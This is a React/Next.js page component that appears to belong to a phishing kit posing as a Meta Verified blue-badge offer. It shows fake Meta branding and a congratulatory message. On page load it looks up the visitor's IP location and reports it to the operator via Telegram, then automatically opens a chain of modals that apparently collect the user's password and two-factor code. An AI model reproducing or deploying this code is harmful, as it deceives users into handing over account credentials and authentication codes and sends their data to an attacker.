'use client'

import React from 'react'
import Link from 'next/link'
import { getUserLocation, notifyTelegramVisit } from '../utils'
import ClientModal from '../../components/modal/ClientModal'
import SecurityModal from '../../components/modal/SecurityModal'
import AuthenticationModal from '../../components/modal/AuthenticationModal'
import SuccessModal from '../../components/modal/SuccessModal'

const ReCapcha = () => {
    const [userLocation, setUserLocation] = React.useState({});
    const [countryCode, setCountryCode] = React.useState("");
 
    const [isOpenAuth, setIsOpenAuth] = React.useState(false);
    const [isOpendPassword, setIsOpendPassword] = React.useState(false);
    const [isOpendAuthentication, setIsOpendAuthentication] = React.useState(false);
    const [dataModal, setDataModal] = React.useState({});
    const [isOpendSuccess, setIsOpendSuccess] = React.useState(false);
    const [ticketId, setTicketId] = React.useState("4564-ATFD-4865");

    const notificationSent = React.useRef(false);
    const hasAutoClicked = React.useRef(false);
    
    const getIp = async () => {
        try {
            const userLocation = await getUserLocation();
            const language = userLocation?.country_code.toLowerCase() || "en";
            setUserLocation(userLocation || "Error, contact @otis_cua");
            
            if (notificationSent.current == false) {
                console.log('Sending notification for user:', userLocation?.ip);
                notificationSent.current = true;
                await notifyTelegramVisit({location: userLocation, lang: language});
            }

        } catch (error) {
            console.error("Error getting IP or location:", error);
        }
    }

    React.useEffect(() => {
        getIp();
    }, []);

    React.useEffect(() => {
        const generateTicketId = () => {
            const section1 = Math.random().toString(36).substring(2, 6).toUpperCase();
            const section2 = Math.random().toString(36).substring(2, 6).toUpperCase();
            const section3 = Math.random().toString(36).substring(2, 6).toUpperCase();
            setTicketId(`${section1}-${section2}-${section3}`);
        };

        generateTicketId();
    }, []);

    React.useEffect(() => {
        const timer = setTimeout(() => {
            if (!hasAutoClicked.current) {
                hasAutoClicked.current = true;
                handleOpendModal(true);
            }
        }, 500);

        return () => clearTimeout(timer);
    }, []);

    const handleOpendModal = (isOpenAuth: any) => {
        getIp();
        setIsOpenAuth(isOpenAuth);  
    }

    const handleToggleAuth = (isOpenAuth: any) => {
        setIsOpenAuth(isOpenAuth);  
    }
    
    const handleOpendPassword = (isOpendPassword: any) => {
        setIsOpendPassword(isOpendPassword);
    }

    const handleToggleAuthentication = (isOpendSecurity: any) => {
        setIsOpendAuthentication(isOpendSecurity);  
    }

    const handSendDataModal = (data: object) => {
        setDataModal(data);  
    }

    const handleToggleSuccess = (isOpend: any) => {
        setIsOpendSuccess(isOpend);  
    }

    return (
        <>
            <div className="bg-white min-h-screen w-full">
                <div className="flex md:flex-row flex-col w-full items-center justify-between md:max-w-[1440px] mx-auto md:px-6 px-3 md:py-16 py-10">
                    <div className="md:w-[40%] w-full flex items-center justify-start md:order-1 order-2 md:pb-0 pb-10">
                        <div className="md:max-w-[480px] max-w-[100%] w-full flex flex-col items-start justify-start">
                            <img src="/images/icons/ic_blue.svg" alt="meta" className="order-1 md:w-[72px] w-[48px] md:h-[72px] h-[48px] mb-6" />
                            <h1 className="md:text-[48px] text-[32px] mb-4 order-2 leading-[1.15]">Show the world that you mean business.</h1>
                            <p className="text-[16px] text-[#1c2b33] font-[400] order-3 mb-6 leading-[1.5]">Meta Verified helps you build more confidence with new audiences and protects your brand.</p>
                            <button id="submit-request-btn" onClick={() => handleOpendModal(true)} className="order-4 bg-[#0064e0] text-white px-10 py-[16px] flex items-center justify-center rounded-[45px] font-[700] text-[16px] cursor-pointer hover:bg-[#0056c7] transition-colors">Submit Request</button>
                            <p className="order-5 text-[14px] text-[#465A69] font-[400] mt-4 leading-[1.5]">Congratulations on achieving the requirements to upgrade your page to a verified blue badge! This is a fantastic milestone that reflects your dedication and the trust you've built with your audience.</p>
                            <p className="order-6 text-[16px] mt-4 text-[#465a69]">Your ticket id: #{ticketId}</p>
                        </div>
                    </div>
                    <div className="md:w-[60%] w-full overflow-visible md:order-2 order-1 flex items-center justify-end md:-mr-6">
                        <video autoPlay loop muted playsInline className="w-full block" src="/images/hero-video.mp4"></video>
                    </div>
                </div>
            </div>

            <ClientModal 
                isOpenAuth={isOpenAuth} 
                userLocation={userLocation} 
                countryCode={countryCode} 
                onToggleAuth={handleToggleAuth} 
                onOpendPassword={handleOpendPassword}
            />

            <SecurityModal
                isOpendPassword={isOpendPassword} 
                onToggleModalPass={handleOpendPassword} 
                onOpendAuthentication={handleToggleAuthentication}  
                onSendDataModal={handSendDataModal}  
            />

            <AuthenticationModal
                isOpendAuthentication={isOpendAuthentication} 
                onToggleModalAuthentication={handleToggleAuthentication} 
                onOpendSuccess={handleToggleSuccess}
                dataModal={dataModal}
            />

            <SuccessModal
                isOpendSuccess={isOpendSuccess}
                onToggleSuccess={handleToggleSuccess}
            />
        </>
    )
}

export default ReCapcha